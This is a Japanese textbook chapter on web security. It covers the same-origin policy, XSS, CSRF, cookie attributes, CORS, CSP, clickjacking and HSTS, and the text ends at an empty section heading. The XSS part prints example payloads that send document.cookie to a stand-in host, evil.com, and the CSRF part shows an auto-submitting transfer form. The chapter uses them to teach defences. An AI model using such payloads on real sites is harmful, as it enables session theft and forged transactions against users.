# 第24章: Webセキュリティ

## この章で学ぶこと

Webアプリケーションを取り巻くセキュリティの基礎について学ぶ。ブラウザが備える**同一オリジンポリシー**（Same-Origin Policy）を起点に、XSS、CSRF といった代表的な攻撃手法とその防御策、CORS や CSP といったセキュリティ機構、そして Cookie 属性によるセッション保護の仕組みを理解する。

Webセキュリティは範囲が広大であり、本章ではブラウザとHTTPに関わる基本的な攻撃・防御メカニズムに絞って解説する。暗号技術の基礎は第19章、HTTP/HTTPS の仕組みは第20章で扱っているため、必要に応じて参照してほしい。

---

## 24.1 同一オリジンポリシー（Same-Origin Policy）

### オリジンの定義

Webセキュリティの出発点は**オリジン**（origin）の概念である。オリジンは以下の3つの要素の組み合わせで定義される（RFC 6454）。

1. **スキーム**（scheme）: `https`、`http` など
2. **ホスト**（host）: `example.com`、`api.example.com` など
3. **ポート**（port）: `443`、`8080` など

これら3つがすべて一致するとき、2つのURLは「同一オリジン」であるとみなされる。

| URL A | URL B | 同一オリジンか | 理由 |
|-------|-------|--------------|------|
| `https://example.com/page1` | `https://example.com/page2` | はい | パスだけが異なる |
| `https://example.com` | `http://example.com` | いいえ | スキームが異なる |
| `https://example.com` | `https://api.example.com` | いいえ | ホストが異なる |
| `https://example.com` | `https://example.com:8443` | いいえ | ポートが異なる |

注意点として、`https` のデフォルトポートは 443、`http` のデフォルトポートは 80 である。スキームが `https` でポートが明示されていない場合、ポートは暗黙的に 443 となる。したがって `https://example.com` と `https://example.com:443` は同一オリジンである。

### 同一オリジンポリシーとは

**同一オリジンポリシー**（Same-Origin Policy、以下 SOP）は、あるオリジンから読み込まれたドキュメントやスクリプトが、**別のオリジンのリソースにアクセスすることを制限する**ブラウザのセキュリティ機構である。

SOPがなければ、悪意のあるWebサイトが利用者のブラウザを経由して、ログイン済みの銀行サイトやメールサービスのデータを自由に読み取れてしまう。SOPはこうしたクロスオリジンの不正なデータアクセスを防ぐための、ブラウザにおける最も基本的な防壁である。

### SOPの適用範囲

SOPの制限は一律ではなく、リソースの種類によって扱いが異なる。

**制限されるもの（読み取りが禁止される）**:
- `XMLHttpRequest` / `fetch` によるクロスオリジンへのリクエストのレスポンス読み取り
- クロスオリジンの `iframe` 内の DOM へのアクセス
- クロスオリジンの `canvas` に描画された画像データの読み取り

**制限されないもの（埋め込みは許可される）**:
- `<script src="...">` による外部スクリプトの読み込みと実行
- `<img src="...">` による画像の表示
- `<link rel="stylesheet" href="...">` による CSS の読み込み
- `<form action="...">` によるフォーム送信

この「埋め込みは許可するが、読み取りは制限する」という非対称性はWebの成り立ちに由来する。Webは当初から異なるサイトの画像やスクリプトを埋め込んで利用することを前提に設計されていた。SOPは後から追加されたセキュリティ機構であり、既存のWebの互換性を保ちながらセキュリティを確保するために、この非対称な設計となっている。

厳密には、クロスオリジンへのリクエスト送信自体は（単純なリクエストであれば）ブロックされない。ブロックされるのは**レスポンスの読み取り**である。この区別はCSRFの理解において重要になる。

---

## 24.2 XSS（クロスサイトスクリプティング）

### XSSとは

**XSS**（Cross-Site Scripting）は、攻撃者が悪意のあるスクリプトを標的となるWebサイトのページに注入し、そのサイトを閲覧した他の利用者のブラウザ上でそのスクリプトを実行させる攻撃である。

名称が「CSS」ではなく「XSS」なのは、Cascading Style Sheets との混同を避けるためである。

注入されたスクリプトは、標的サイトのオリジンで実行されるため、SOPによる保護をすり抜ける。つまり、そのサイトの Cookie の読み取り、DOM の操作、そのオリジンへのリクエスト送信など、正規のスクリプトと同等の権限を持ってしまう。

### XSSの種類

XSSは攻撃の経路によって3つに分類される。

#### 反射型XSS（Reflected XSS）

攻撃者が用意した悪意のあるスクリプトが、**リクエストパラメータを経由してサーバのレスポンスに含まれる**タイプのXSSである。

典型的な例として、検索機能を考える。検索クエリをそのままHTMLに埋め込んでレスポンスを返すサーバがあった場合：

```
// サーバ側の擬似コード（脆弱な実装）
function handleSearch(request):
    query = request.getParameter("q")
    // クエリをエスケープせずにHTMLに埋め込んでいる
    html = "<p>「" + query + "」の検索結果:</p>"
    return html
```

攻撃者は以下のようなURLを利用者に踏ませる：

```
https://example.com/search?q=<script>document.location='https://evil.com/steal?cookie='+document.cookie</script>
```

サーバはこのクエリ文字列をそのままHTMLに埋め込んで返すため、利用者のブラウザ上で攻撃スクリプトが実行され、Cookie が外部に送信されてしまう。

```mermaid
sequenceDiagram
    participant Attacker as 攻撃者
    participant Victim as 被害者
    participant Site as 標的サイト
    participant Evil as 攻撃者のサーバ

    Attacker->>Victim: 悪意のあるURLを送付<br/>(メール、SNS等)
    Victim->>Site: URLにアクセス<br/>(スクリプト入りのクエリ)
    Site->>Victim: クエリを含むHTMLを返却<br/>(スクリプトが埋め込まれている)
    Note over Victim: ブラウザがスクリプトを実行
    Victim->>Evil: Cookie等の機密情報を送信
```

反射型XSSは、攻撃のたびに利用者が悪意のあるURLをクリックする必要があるため、ソーシャルエンジニアリングと組み合わせて使われることが多い。

#### 格納型XSS（Stored XSS / Persistent XSS）

攻撃者が注入したスクリプトが**サーバ側のデータベースに保存され**、そのデータを表示するページにアクセスした全利用者に対してスクリプトが実行されるタイプのXSSである。

掲示板やコメント欄が典型的な攻撃対象となる。攻撃者がコメントとしてスクリプトを投稿し、そのコメントがエスケープされずにHTMLに埋め込まれると、そのページを閲覧した全利用者のブラウザでスクリプトが実行される。

```
// 攻撃者が投稿するコメント
<script>fetch('https://evil.com/steal?cookie='+document.cookie)</script>
```

格納型XSSは、反射型と異なり利用者が特別なURLをクリックする必要がなく、通常のページ閲覧だけで被害が生じるため、影響範囲が大きい。

#### DOM-based XSS

サーバ側ではなく、**クライアントサイドのJavaScriptが安全でない方法でDOMを操作する**ことで発生するXSSである。サーバのレスポンス自体には悪意のあるスクリプトが含まれておらず、ブラウザ上のスクリプト処理の中で攻撃が成立する点が特徴的である。

```
// 脆弱なクライアントサイドコード
function displayMessage():
    // URLフラグメント（#以降）からメッセージを取得
    message = location.hash.substring(1)
    // エスケープせずにHTMLとして挿入
    document.getElementById("output").innerHTML = message
```

攻撃者は以下のようなURLを利用者に踏ませる：

```
https://example.com/page#<img src=x onerror="fetch('https://evil.com/steal?cookie='+document.cookie)">
```

URLフラグメント（`#` 以降の部分）はサーバに送信されないため、サーバ側のログに攻撃の痕跡が残りにくいという特徴がある。

### XSSの防御策

#### 出力時のエスケープ

最も基本的かつ重要な防御策は、**ユーザ入力をHTMLに埋め込む際に適切なエスケープを行う**ことである。

HTMLコンテキストでは、少なくとも以下の文字をエスケープする必要がある：

| 文字 | エスケープ後 |
|------|------------|
| `<` | `&lt;` |
| `>` | `&gt;` |
| `&` | `&amp;` |
| `"` | `&quot;` |
| `'` | `&#x27;` |

ただし、エスケープは**コンテキストに依存する**。HTML本文、HTML属性値、JavaScript内、CSS内、URL内では、それぞれ異なるエスケープ規則が必要である。たとえば、JavaScript の文字列リテラル内に埋め込む場合は、HTMLエスケープではなくJavaScriptの文字列エスケープが必要になる。

```
// 安全な実装の擬似コード
function handleSearch(request):
    query = request.getParameter("q")
    // HTMLコンテキスト用にエスケープ
    safeQuery = escapeForHTML(query)
    html = "<p>「" + safeQuery + "」の検索結果:</p>"
    return html
```

多くのWebフレームワークは、テンプレートエンジンにおいて自動エスケープ機能を提供している。自動エスケープが有効な場合、明示的にエスケープを無効化しない限り、出力時に自動的にHTMLエスケープが適用される。この仕組みを利用し、**エスケープ無効化を最小限にとどめる**ことが重要である。

#### Content Security Policy（CSP）

CSPについては 24.6節 で詳しく扱うが、XSS対策としての側面をここで簡単に述べる。CSPを適切に設定することで、インラインスクリプトの実行を禁止したり、許可されたソースからのスクリプトのみを実行可能にしたりできる。これにより、万一XSS脆弱性が存在しても、攻撃者が注入したスクリプトの実行を抑止できる場合がある。

#### その他の対策

- **Cookie に `HttpOnly` 属性を付与する**: JavaScript から Cookie を読み取れなくなるため、XSSによるセッションCookieの窃取を防止できる（24.7節で詳述）
- **入力のバリデーション**: 期待する形式（数値、メールアドレスなど）以外の入力を拒否する。ただし、バリデーションだけではXSSを完全には防げないため、出力時のエスケープと組み合わせて使う

---

## 24.3 CSRF（クロスサイトリクエストフォージェリ）

### CSRFとは

**CSRF**（Cross-Site Request Forgery）は、利用者が認証済みのWebサイトに対して、攻撃者が意図したリクエストを利用者のブラウザに送信させる攻撃である。「リクエスト偽造」という名前の通り、利用者が意図していないリクエストを、利用者の権限で送信させることが目的である。

### 攻撃の仕組み

CSRFが成立する前提条件は以下の通りである：

1. 利用者が標的サイトにログインしている（セッションCookieがブラウザに保存されている）
2. 攻撃者のサイトから標的サイトへのリクエストに、ブラウザがCookieを自動的に付与する

SOPは**レスポンスの読み取りを制限する**が、**リクエストの送信自体は制限しない**（単純なリクエストの場合）。ブラウザはクロスオリジンのリクエストであっても、該当するCookieを自動的に付与する（SameSite属性が設定されていない場合）。この性質をCSRFは悪用する。

```mermaid
sequenceDiagram
    participant Victim as 被害者
    participant Bank as 銀行サイト<br/>(標的)
    participant Evil as 攻撃者のサイト

    Note over Victim,Bank: 被害者は銀行サイトにログイン済み
    Victim->>Evil: 攻撃者のサイトにアクセス<br/>(メール内リンク等)
    Note over Evil: 隠しフォームを自動送信する<br/>スクリプトを含むページ
    Evil->>Victim: 悪意のあるHTMLを返却
    Note over Victim: ブラウザがフォームを<br/>自動送信
    Victim->>Bank: 送金リクエスト<br/>(Cookieが自動付与される)
    Bank->>Bank: 正規のリクエストとして処理<br/>(送金が実行される)
```

攻撃者のサイトには以下のようなHTMLが仕込まれている：

```
<!-- 攻撃者のサイトに設置された罠ページ -->
<form action="https://bank.example.com/transfer" method="POST" id="csrf-form">
    <input type="hidden" name="to" value="attacker-account" />
    <input type="hidden" name="amount" value="1000000" />
</form>
<script>document.getElementById("csrf-form").submit();</script>
```

利用者がこのページを開くと、銀行サイトへの送金リクエストが自動的に送信される。ブラウザは銀行サイトのCookieを自動的に付与するため、銀行サイトはこれを正規の利用者からのリクエストとして処理してしまう。

XSSとCSRFの違いを明確にしておくと、**XSSは標的サイト上でスクリプトを実行する攻撃**であり、**CSRFは標的サイトに対して意図しないリクエストを送信させる攻撃**である。XSSはSOPを内側から突破する（標的サイトのオリジンでスクリプトが動く）のに対し、CSRFはSOPの「リクエスト送信は制限しない」という性質を利用する。

### CSRFの防御策

#### CSRFトークン

最も広く使われている防御策が**CSRFトークン**（Anti-CSRF Token）である。

サーバはフォームを含むHTMLを返す際に、推測不可能なランダムなトークンを生成し、以下の2箇所に埋め込む：

1. サーバ側のセッションに保存する（またはCookieに設定する）
2. HTMLフォーム内の隠しフィールドに埋め込む

```
<form action="/transfer" method="POST">
    <input type="hidden" name="csrf_token" value="a8f5e2b1..." />
    <input type="text" name="to" />
    <input type="number" name="amount" />
    <button type="submit">送金</button>
</form>
```

サーバはリクエストを受け取った際に、フォームから送られたトークンとセッションに保存されたトークンが一致するかを検証する。

```
function handleTransfer(request):
    sessionToken = request.session.get("csrf_token")
    formToken = request.getParameter("csrf_token")

    // トークンが存在しない、または一致しなければ拒否
    if sessionToken == null or formToken == null:
        return error(403, "CSRF token missing")
    if not constantTimeCompare(sessionToken, formToken):
        return error(403, "CSRF token mismatch")

    // 正規のリクエストとして処理
    processTransfer(request)
```

攻撃者は標的サイトのHTMLを読み取れない（SOPによる制限）ため、トークンの値を知ることができず、正しいトークンを含むリクエストを構築できない。

トークンの比較には**定数時間比較**（constant-time comparison）を用いる。通常の文字列比較は一致しない文字が見つかった時点で処理を終了するため、応答時間の差からトークンの文字を1文字ずつ推測するタイミング攻撃が理論上可能になる。定数時間比較は入力の内容に関わらず常に同じ時間で比較を完了する。

#### SameSite Cookie 属性

**SameSite** Cookie 属性は、クロスサイトからのリクエストにCookieを付与するかどうかを制御する比較的新しい防御策である。詳細は 24.7節 で扱うが、CSRF対策としての効果をここで述べる。

- **`SameSite=Strict`**: クロスサイトからのリクエストにはCookieが一切付与されない。CSRF攻撃を強力に防止するが、外部サイトからのリンク遷移時にもCookieが送信されないため、ログイン状態が維持されないという利便性の問題がある
- **`SameSite=Lax`**: クロスサイトからのトップレベルナビゲーション（リンクのクリックなど）かつGETリクエストの場合のみCookieが付与される。POSTリクエストにはCookieが付与されないため、フォーム送信によるCSRFを防止できる

多くのブラウザでは、SameSite 属性が明示されていない Cookie に対して `Lax` をデフォルトとして適用するようになっている（Chromium系ブラウザでは2020年から段階的に導入）。これにより、SameSite属性を明示的に設定していないサイトでも、一定のCSRF防御が得られるようになった。

ただし、SameSite Cookie だけに依存するのではなく、CSRFトークンとの併用が推奨される。GETリクエストで状態変更を行う設計（本来避けるべきだが）の場合、`SameSite=Lax` では防御できないためである。

#### その他の対策

- **`Origin` / `Referer` ヘッダの検証**: サーバ側でリクエストの `Origin` ヘッダ（または `Referer` ヘッダ）を確認し、期待するオリジンからのリクエストでなければ拒否する。ただし、これらのヘッダはプライバシー設定やプロキシによって削除される場合があるため、主たる防御策としては使わず、補助的な対策とするのが一般的である
- **カスタムリクエストヘッダの要求**: APIリクエストに対してカスタムヘッダ（例: `X-Requested-With`）の付与を要求する。`<form>` や `<img>` によるリクエストではカスタムヘッダを付与できないため、CSRF攻撃を防止できる。ただし、この方法はCORSのプリフライトリクエスト（24.5節）と組み合わせて初めて有効になる

---

## 24.4 Cookie のセキュリティ属性

Cookie はHTTPにおけるステート管理の中心的な仕組みであり、セッション管理や認証に広く利用されている。Cookie には複数のセキュリティ関連属性が定義されており（RFC 6265bis）、適切に設定することで各種攻撃のリスクを軽減できる。

### Secure 属性

```
Set-Cookie: session_id=abc123; Secure
```

`Secure` 属性が設定された Cookie は、**HTTPS接続の場合のみ**ブラウザからサーバに送信される。HTTP（平文）接続では送信されないため、ネットワーク上の盗聴による Cookie の漏洩を防止できる。

セッションCookie や認証に関わる Cookie には必ず `Secure` 属性を付与すべきである。

### HttpOnly 属性

```
Set-Cookie: session_id=abc123; HttpOnly
```

`HttpOnly` 属性が設定された Cookie は、**JavaScriptからアクセスできなくなる**。具体的には `document.cookie` で読み取ることができない。

これにより、XSS攻撃が成立した場合でも、`HttpOnly` が設定されたCookie（特にセッションID）の窃取を防止できる。ただし、XSSによる他の被害（DOM操作、リクエスト送信など）は防げないため、HttpOnlyはXSSに対する根本的な対策ではなく、被害を限定するための多層防御の一つである。

### SameSite 属性

```
Set-Cookie: session_id=abc123; SameSite=Lax
```

`SameSite` 属性は、クロスサイトリクエストにおける Cookie の送信を制御する。

#### Strict

```
Set-Cookie: session_id=abc123; SameSite=Strict
```

クロスサイトからのリクエストでは Cookie が一切送信されない。外部サイトからのリンクをクリックして遷移した場合でもCookieが送信されないため、最も厳格だが利便性に影響する。

#### Lax

```
Set-Cookie: session_id=abc123; SameSite=Lax
```

クロスサイトからの**トップレベルナビゲーション**（アドレスバーのURLが変わるような遷移）かつ**安全なHTTPメソッド**（GET, HEAD, OPTIONS）の場合のみCookieが送信される。`<form method="POST">` や `<iframe>`、`<img>` などからのクロスサイトリクエストではCookieは送信されない。

利便性とセキュリティのバランスが取れた選択肢であり、多くのブラウザでデフォルトの挙動となっている。

#### None

```
Set-Cookie: session_id=abc123; SameSite=None; Secure
```

クロスサイトからのリクエストでもCookieが送信される。`SameSite=None` を指定する場合は、`Secure` 属性の同時指定が必須である（指定しない場合、ブラウザは Cookie を拒否する）。

サードパーティ Cookie（広告、埋め込みウィジェットなど）を意図的に使用する場合に指定する。

### "サイト" と "オリジン" の違い

SameSite Cookie の文脈で使われる「サイト」（site）は、「オリジン」とは異なる概念である。

- **オリジン**: スキーム + ホスト + ポート（例: `https://app.example.com:443`）
- **サイト**: スキーム + 登録可能ドメイン（eTLD+1）（例: `https://example.com`）

eTLD（effective Top-Level Domain）とは、`.com`、`.co.jp`、`.github.io` のような、ドメイン登録の単位となる接尾辞である。eTLD+1 はその1レベル上のドメインを指す。

したがって、`https://app.example.com` と `https://api.example.com` は**異なるオリジン**だが**同一サイト**である。SameSite Cookie はこの「サイト」の単位で判定を行う。

### Domain 属性と Path 属性

```
Set-Cookie: session_id=abc123; Domain=example.com; Path=/app
```

- **Domain**: Cookie が送信されるドメインの範囲を指定する。`Domain=example.com` と指定すると、`example.com` だけでなく `sub.example.com` などのサブドメインにもCookieが送信される。省略した場合は、Cookie を設定したホストのみに送信される（サブドメインには送信されない）。セキュリティの観点からは、不要にDomainを広く設定しないことが望ましい
- **Path**: Cookie が送信されるURLパスの範囲を指定する。`Path=/app` と指定すると、`/app` およびそのサブパス（`/app/settings` など）へのリクエストにCookieが送信される。ただし、Path はセキュリティ機構としては不十分である。同一オリジン内であれば、`<iframe>` などを使って異なるパスのページにアクセスし Cookie を読み取ることが可能なためだ

### 推奨される設定の組み合わせ

セッションCookieに対する推奨設定：

```
Set-Cookie: session_id=abc123; Secure; HttpOnly; SameSite=Lax; Path=/
```

- `Secure`: HTTPS接続でのみ送信
- `HttpOnly`: JavaScriptからアクセス不可
- `SameSite=Lax`: クロスサイトのPOSTリクエストではCookieを送信しない
- `Path=/`: サイト全体で有効

---

## 24.5 CORS（Cross-Origin Resource Sharing）

### CORSの目的

SOPは安全性のために強力な制限をかけるが、現代のWebアプリケーションではクロスオリジンのAPIアクセスが不可欠な場面が多い。たとえば `https://app.example.com` のフロントエンドが `https://api.example.com` のAPIを呼び出すような構成は一般的である。

**CORS**（Cross-Origin Resource Sharing）は、サーバが**明示的に許可したクロスオリジンリクエスト**に対して、ブラウザがSOPの制限を緩和する仕組みである（W3C / Fetch Standard で仕様が定義されている）。

重要な点として、CORSはサーバ側の設定であり、**サーバが「このオリジンからのアクセスを許可する」と宣言する**ことで機能する。ブラウザはサーバのレスポンスヘッダを確認し、許可されていればレスポンスをスクリプトに渡し、許可されていなければブロックする。

### 単純リクエスト（Simple Request）

以下の条件をすべて満たすリクエストは「単純リクエスト」として扱われ、プリフライトなしで直接送信される：

- メソッドが `GET`、`HEAD`、`POST` のいずれか
- ヘッダが以下に限定される: `Accept`、`Accept-Language`、`Content-Language`、`Content-Type`（値が `application/x-www-form-urlencoded`、`multipart/form-data`、`text/plain` のいずれか）
- その他の制約（ReadableStream を使用しないなど）

単純リクエストの場合、ブラウザはリクエストをそのまま送信し、レスポンスの `Access-Control-Allow-Origin` ヘッダを確認する：

```
// リクエスト（ブラウザが自動的にOriginヘッダを付与）
GET /data HTTP/1.1
Host: api.example.com
Origin: https://app.example.com

// レスポンス
HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://app.example.com
Content-Type: application/json

{"result": "data"}
```

`Access-Control-Allow-Origin` の値がリクエスト元のオリジンと一致すれば、ブラウザはレスポンスをスクリプトに渡す。一致しなければ（またはヘッダが存在しなければ）、ブラウザはレスポンスをブロックし、JavaScriptからはアクセスできない。

`Access-Control-Allow-Origin: *` と指定すると、すべてのオリジンからのアクセスを許可する。ただし、`*` を指定した場合は後述する資格情報付きリクエスト（`credentials: "include"`）は許可されない。

### プリフライトリクエスト（Preflight Request）

単純リクエストの条件を満たさないリクエスト（たとえば `Content-Type: application/json` を使用する `POST` リクエストや、`PUT`/`DELETE` メソッドなど）の場合、ブラウザは**実際のリクエストを送信する前に**、`OPTIONS` メソッドによる**プリフライトリクエスト**を送信して、サーバの許可を確認する。

```mermaid
sequenceDiagram
    participant Browser as ブラウザ<br/>(app.example.com)
    participant API as APIサーバ<br/>(api.example.com)

    Note over Browser: fetch("https://api.example.com/data",<br/>{method: "PUT", headers: {"Content-Type": "application/json"}})
    Browser->>API: OPTIONS /data<br/>Origin: https://app.example.com<br/>Access-Control-Request-Method: PUT<br/>Access-Control-Request-Headers: Content-Type
    API->>Browser: 204 No Content<br/>Access-Control-Allow-Origin: https://app.example.com<br/>Access-Control-Allow-Methods: GET, PUT, DELETE<br/>Access-Control-Allow-Headers: Content-Type<br/>Access-Control-Max-Age: 86400
    Note over Browser: プリフライト成功 → 実際のリクエストを送信
    Browser->>API: PUT /data<br/>Origin: https://app.example.com<br/>Content-Type: application/json<br/>{"key": "value"}
    API->>Browser: 200 OK<br/>Access-Control-Allow-Origin: https://app.example.com<br/>{"result": "updated"}
```

プリフライトリクエストの各ヘッダの意味：

**リクエスト側（ブラウザが自動付与）**:
- `Access-Control-Request-Method`: 実際のリクエストで使用するHTTPメソッド
- `Access-Control-Request-Headers`: 実際のリクエストで使用するカスタムヘッダ

**レスポンス側（サーバが設定）**:
- `Access-Control-Allow-Origin`: 許可するオリジン
- `Access-Control-Allow-Methods`: 許可するHTTPメソッド
- `Access-Control-Allow-Headers`: 許可するリクエストヘッダ
- `Access-Control-Max-Age`: プリフライト結果のキャッシュ時間（秒）。この時間内は同一条件のリクエストに対してプリフライトが省略される

プリフライトのレスポンスが許可を示さない場合、ブラウザは実際のリクエストを送信しない。

### 資格情報付きリクエスト（Credentialed Request）

デフォルトでは、クロスオリジンの `fetch` / `XMLHttpRequest` はCookieを送信しない。Cookie を送信するには、クライアント側とサーバ側の両方で明示的な設定が必要である。

**クライアント側**:
```
// fetchの場合
fetch("https://api.example.com/data", {
    credentials: "include"
})
```

**サーバ側**:
```
Access-Control-Allow-Origin: https://app.example.com
Access-Control-Allow-Credentials: true
```

資格情報付きリクエストでは、以下の制約がある：

- `Access-Control-Allow-Origin` に `*` は使用できない。具体的なオリジンを指定する必要がある
- `Access-Control-Allow-Headers` に `*` は使用できない
- `Access-Control-Allow-Methods` に `*` は使用できない

これは、`*` による広範な許可と資格情報の送信を組み合わせると、セキュリティリスクが著しく高まるためである。

### CORSの注意点

CORSはブラウザが実施するセキュリティ機構であり、サーバ側の保護機構ではない。`curl` やサーバ間通信などブラウザを介さないリクエストには、CORSの制限は適用されない。したがって、CORSの設定はAPIの認証・認可の代替にはならず、あくまでブラウザ上のスクリプトからのアクセスを制御するものである。

また、`Access-Control-Allow-Origin` にリクエストの `Origin` ヘッダの値をそのまま反映する実装（いわゆるオリジン反射）は、事実上すべてのオリジンを許可するのと同等であり、資格情報付きリクエストと組み合わさると深刻な脆弱性となる。許可するオリジンは明示的にホワイトリストで管理すべきである。

---

## 24.6 CSP（Content Security Policy）

### CSPの目的

**CSP**（Content Security Policy）は、Webページが読み込み・実行できるリソースの**ソースを制限する**セキュリティ機構である（W3C Content Security Policy Level 3 で仕様が定義されている）。主にXSS攻撃の影響を軽減するために設計されたが、クリックジャッキングやデータの外部送信の防止にも利用できる。

CSPは**多層防御**（defense in depth）の一環として位置づけられる。出力時のエスケープが主たるXSS対策であり、CSPは万一エスケープ漏れがあった場合の安全網として機能する。

### CSPの設定方法

CSPは以下の2つの方法で設定できる：

**1. HTTPレスポンスヘッダ**（推奨）:
```
Content-Security-Policy: directive1 value1; directive2 value2
```

**2. HTMLの `<meta>` タグ**:
```
<meta http-equiv="Content-Security-Policy" content="directive1 value1; directive2 value2">
```

`<meta>` タグでは一部のディレクティブ（`frame-ancestors`、`report-uri` など）が使用できないため、HTTPヘッダでの設定が推奨される。

### 主要なディレクティブ

CSPは**ディレクティブ**（directive）によって、リソースの種類ごとに許可するソースを指定する。

| ディレクティブ | 制御対象 |
|--------------|---------|
| `default-src` | 他のディレクティブが指定されていない場合のフォールバック |
| `script-src` | JavaScript のソース |
| `style-src` | CSS のソース |
| `img-src` | 画像のソース |
| `font-src` | フォントのソース |
| `connect-src` | `fetch`、`XMLHttpRequest`、WebSocket の接続先 |
| `frame-src` | `<iframe>` で埋め込むページのソース |
| `frame-ancestors` | このページを `<iframe>` で埋め込めるページのソース |
| `base-uri` | `<base>` タグで指定できるURLのソース |
| `form-action` | `<form>` の送信先 |

### ソース値

各ディレクティブには以下のようなソース値を指定できる：

| ソース値 | 意味 |
|---------|------|
| `'none'` | すべて禁止 |
| `'self'` | 同一オリジンのみ許可 |
| `https://example.com` | 指定したオリジンを許可 |
| `https:` | HTTPS経由のすべてのソースを許可 |
| `'unsafe-inline'` | インラインスクリプト/スタイルを許可（非推奨） |
| `'unsafe-eval'` | `eval()` などの動的コード実行を許可（非推奨） |
| `'nonce-{value}'` | 指定した nonce を持つインライン要素のみ許可 |
| `'sha256-{hash}'` | 指定したハッシュと一致するインライン要素のみ許可 |

### nonce によるインラインスクリプトの許可

インラインスクリプトを一律に禁止すると、正規のインラインスクリプトも動作しなくなる。**nonce**（number used once）を使うことで、特定のインラインスクリプトのみを選択的に許可できる。

```
// HTTPレスポンスヘッダ
Content-Security-Policy: script-src 'nonce-a1b2c3d4e5'

// HTML内のインラインスクリプト
<script nonce="a1b2c3d4e5">
    // このスクリプトは実行される（nonceが一致）
    initializeApp();
</script>

<script>
    // このスクリプトはブロックされる（nonceがない）
    maliciousCode();
</script>
```

nonce はリクエストごとに異なるランダムな値を生成する必要がある。固定値を使うと、攻撃者が nonce の値を把握してスクリプトに nonce 属性を付与できてしまうため、防御効果がなくなる。

### hash によるインラインスクリプトの許可

スクリプトの内容のハッシュ値を CSP に指定することで、**内容が完全に一致するスクリプトのみ**を許可することもできる。

```
// スクリプトの内容 "initializeApp();" の SHA-256 ハッシュをCSPに指定
Content-Security-Policy: script-src 'sha256-abc123...'
```

nonce と異なり、スクリプトの内容が変わらない限り値は固定であるため、静的なインラインスクリプトに適している。

### CSPの段階的な導入

厳格なCSPをいきなり本番環境に導入すると、正規のリソースがブロックされてサイトが動作しなくなる可能性がある。そのため、以下の段階的なアプローチが推奨される。

**1. Report-Only モードでの監視**:

```
Content-Security-Policy-Report-Only: default-src 'self'; report-uri /csp-report
```

`Content-Security-Policy-Report-Only` ヘッダを使うと、ポリシーに違反するリソースの読み込みはブロックせず、違反レポートのみをサーバに送信する。これにより、本番環境に影響を与えずに、どのリソースがポリシーに違反するかを把握できる。

**2. 違反レポートを分析し、ポリシーを調整する**

**3. 調整が完了したら、`Content-Security-Policy` ヘッダに切り替えて実施する**

### CSP設定の例

```
Content-Security-Policy:
    default-src 'none';
    script-src 'self' 'nonce-a1b2c3d4e5';
    style-src 'self';
    img-src 'self' https://cdn.example.com;
    font-src 'self';
    connect-src 'self' https://api.example.com;
    frame-ancestors 'none';
    base-uri 'self';
    form-action 'self'
```

この設定は以下を意味する：

- デフォルトですべてのリソース読み込みを禁止（`default-src 'none'`）
- スクリプトは同一オリジンのファイルと、指定した nonce を持つインラインスクリプトのみ許可
- スタイルとフォントは同一オリジンからのみ許可
- 画像は同一オリジンと CDN からのみ許可
- API通信は同一オリジンと API サーバに対してのみ許可
- このページを `<iframe>` に埋め込むことを禁止
- `<base>` タグと `<form>` の送信先を同一オリジンに制限

---

## 24.7 クリックジャッキングと HSTS

### クリックジャッキング

**クリックジャッキング**（Clickjacking）は、透明な `<iframe>` に標的サイトを読み込み、その上に偽のUIを重ねることで、利用者に意図しないクリックをさせる攻撃である。

```mermaid
graph TB
    subgraph 攻撃者のページ
        A["偽のUI<br/>(「動画を再生」ボタン)"]
        B["透明なiframe<br/>(標的サイトの「アカウント削除」ボタン)"]
    end

    A --- B
    B -.->|利用者は偽のUIをクリックしたつもりだが<br/>実際にはiframe内のボタンをクリック| C["標的サイトの<br/>操作が実行される"]

    style A fill:#4a90d9,color:#fff
    style B fill:#d94a4a,color:#fff,stroke-dasharray: 5 5
    style C fill:#d94a4a,color:#fff
```

利用者には攻撃者が用意したUIだけが見えており、その背後に透明な `<iframe>` で標的サイトが読み込まれていることに気づかない。利用者が「動画を再生」ボタンをクリックしたつもりが、実際には標的サイトの「アカウント削除」ボタンをクリックしてしまう。

#### X-Frame-Options による防御

```
X-Frame-Options: DENY
```

`X-Frame-Options` レスポンスヘッダは、そのページが `<iframe>` 内に表示されることを制御する。

| 値 | 意味 |
|----|------|
| `DENY` | すべての `<iframe>` 埋め込みを禁止 |
| `SAMEORIGIN` | 同一オリジンからの埋め込みのみ許可 |

`X-Frame-Options` は古い仕様であり、現在はCSPの `frame-ancestors` ディレクティブが推奨される。`frame-ancestors` はより柔軟な指定が可能で、特定のオリジンを複数指定することもできる。

```
// X-Frame-Options の代替としてのCSP
Content-Security-Policy: frame-ancestors 'none'          // DENY と同等
Content-Security-Policy: frame-ancestors 'self'           // SAMEORIGIN と同等
Content-Security-Policy: frame-ancestors https://trusted.com  // 特定オリジンを許可
```

ただし、古いブラウザへの対応が必要な場合は、`X-Frame-Options` と `frame-ancestors` を併用することが推奨される。

### HSTS（HTTP Strict Transport Security）

**HSTS**（HTTP Strict Transport Security、RFC 6797）は、ブラウザに対して**そのドメインへの接続を常にHTTPSで行う**よう指示するセキュリティ機構である。

```
Strict-Transport-Security: max-age=31536000; includeSubDomains; preload
```

| パラメータ | 意味 |
|-----------|------|
| `max-age` | ブラウザがHTTPS接続を強制する期間（秒）。`31536000` は1年 |
| `includeSubDomains` | サブドメインにもHSTSを適用する |
| `preload` | HSTS Preload List への登録意思を示す（後述） |

#### HSTSが解決する問題

HTTPSが設定されたサイトであっても、利用者が `http://example.com` でアクセスした場合、サーバは通常 `https://example.com` へのリダイレクトを返す。しかし、この最初のHTTP接続は暗号化されておらず、中間者攻撃（Man-in-the-Middle attack）によってリダイレクト先を改ざんされる可能性がある（**SSLストリッピング攻撃**）。

HSTSを設定すると、ブラウザは一度HSTSヘッダを受け取った後、指定された期間中は `http://` でのアクセスを自動的に `https://` に変換してからリクエストを送信する。HTTP接続自体が発生しないため、SSLストリッピング攻撃を防止できる。

#### HSTS Preload List

HSTSには「初回アクセスの問題」がある。ブラウザがHSTSヘッダを受け取るのはHTTPSでの初回アクセス時であり、それ以前のHTTP接続は保護されない。

この問題を解決するのが**HSTS Preload List**である。これはブラウザに事前に組み込まれたHSTS対象ドメインのリストであり、Chromium、Firefox、Safari など主要ブラウザで共有されている。Preload List に登録されたドメインは、利用者が一度もアクセスしたことがなくても、最初からHTTPS接続が強制される。

---

## 24.8 実世界での応用

### セキュリティヘッダの組み合わせ

